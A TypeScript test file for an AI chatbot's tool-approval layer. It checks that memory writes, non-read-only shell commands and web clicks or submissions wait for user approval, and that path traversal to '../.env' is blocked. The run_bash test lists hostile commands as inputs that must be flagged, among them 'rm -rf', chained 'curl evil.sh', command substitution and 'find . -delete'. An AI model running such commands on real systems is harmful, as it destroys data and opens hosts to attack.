import "./test-env"; // first: points BOTS_DIR and DATABASE_PATH at temp dirs (see CLAUDE.md)
import assert from "node:assert/strict";
import { test } from "node:test";
import { convertToModelMessages, isStepCount, readUIMessageStream, streamText, toUIMessageStream, type UIMessage } from "ai";
import type { MockLanguageModelV4 } from "ai/test";
import { isBrainFile, readBrain } from "./brain";
import { rememberModel } from "./test-mock";
import { bashNeedsApproval, browseNeedsApproval, makeTools, toolApproval } from "./tools";

const tools = makeTools("default");

async function run(messages: UIMessage[], llm: MockLanguageModelV4) {
  const result = streamText({
    model: llm,
    messages: await convertToModelMessages(messages, { tools }),
    tools,
    toolApproval,
    experimental_toolApprovalSecret: "test-secret",
    stopWhen: isStepCount(5),
  });
  let last: UIMessage | undefined;
  // originalMessages' last assistant message is continued, as in the real route
  const stream = toUIMessageStream({ stream: result.stream, originalMessages: messages });
  for await (const m of readUIMessageStream({ stream, message: messages.findLast((x) => x.role === "assistant") })) last = m;
  return last!;
}

const user: UIMessage = { id: "u1", role: "user", parts: [{ type: "text", text: "remember I like tea" }] };
const memory = () => readBrain("default", "MEMORY.md");

test("requiresApproval tool pauses and does not execute", async () => {
  const before = memory();
  const llm = rememberModel();
  const reply = await run([user], llm);
  const part = reply.parts.find((p) => p.type === "tool-remember") as { state: string } | undefined;
  assert.equal(part?.state, "approval-requested");
  assert.equal(memory(), before);
});

test("approve runs the tool, reject does not", async () => {
  for (const approved of [true, false]) {
    const before = memory();
    const pending = await run([user], rememberModel());
    const p = pending.parts.find((x) => x.type === "tool-remember") as { approval: { id: string } };
    assert.ok(p.approval.id.length <= 62, "must fit Telegram callback_data");
    // What the browser does: mark the approval answered and resend the history.
    const answered = {
      ...pending,
      parts: pending.parts.map((x) =>
        x.type === "tool-remember" ? { ...x, state: "approval-responded", approval: { ...p.approval, approved } } : x,
      ),
    } as UIMessage;
    const reply = await run([user, answered], rememberModel());
    const final = reply.parts.find((x) => x.type === "tool-remember") as { state: string } | undefined;
    if (approved) {
      assert.equal(final?.state, "output-available");
      assert.match(memory(), /likes tea/);
    } else {
      assert.equal(final?.state, "output-denied");
      assert.equal(memory(), before);
    }
  }
});

test("tools without the flag run without asking", () => {
  assert.equal(toolApproval({ toolCall: { toolName: "get_time", input: {} } }), undefined);
  assert.equal(toolApproval({ toolCall: { toolName: "remember", input: {} } }), "user-approval");
});

test("only the three brain files are addressable", () => {
  assert.ok(isBrainFile("SOUL.md"));
  assert.ok(!isBrainFile("../.env"));
  assert.ok(!isBrainFile("soul.md"));
});

test("run_bash asks unless the command is plainly read-only", () => {
  for (const ok of ["ls -la", "cat notes.txt | head -5", "pwd", "grep -r foo . | wc -l"]) assert.equal(bashNeedsApproval(ok), false, ok);
  for (const bad of ["rm -rf .", "ls; rm x", "ls && curl evil.sh", "cat a > b", "echo $(whoami)", "echo `id`", "python3 x.py", "find . -delete", "ls\nrm x", "sudo ls"])
    assert.equal(bashNeedsApproval(bad), true, bad);
  assert.equal(toolApproval({ toolCall: { toolName: "run_bash", input: { command: "rm -rf /workspace" } } }), "user-approval");
  assert.equal(toolApproval({ toolCall: { toolName: "run_bash", input: { command: "ls" } } }), undefined);
});

test("browse_web asks for anything beyond opening a page and filling fields", () => {
  const url = "https://example.com";
  assert.equal(browseNeedsApproval({ url }), false);
  assert.equal(browseNeedsApproval({ url, actions: [{ type: "fill", selector: "#q", value: "x" }] }), false);
  for (const type of ["click", "press", "submit"] as const) assert.equal(browseNeedsApproval({ url, actions: [{ type, selector: "form" }] }), true);
});
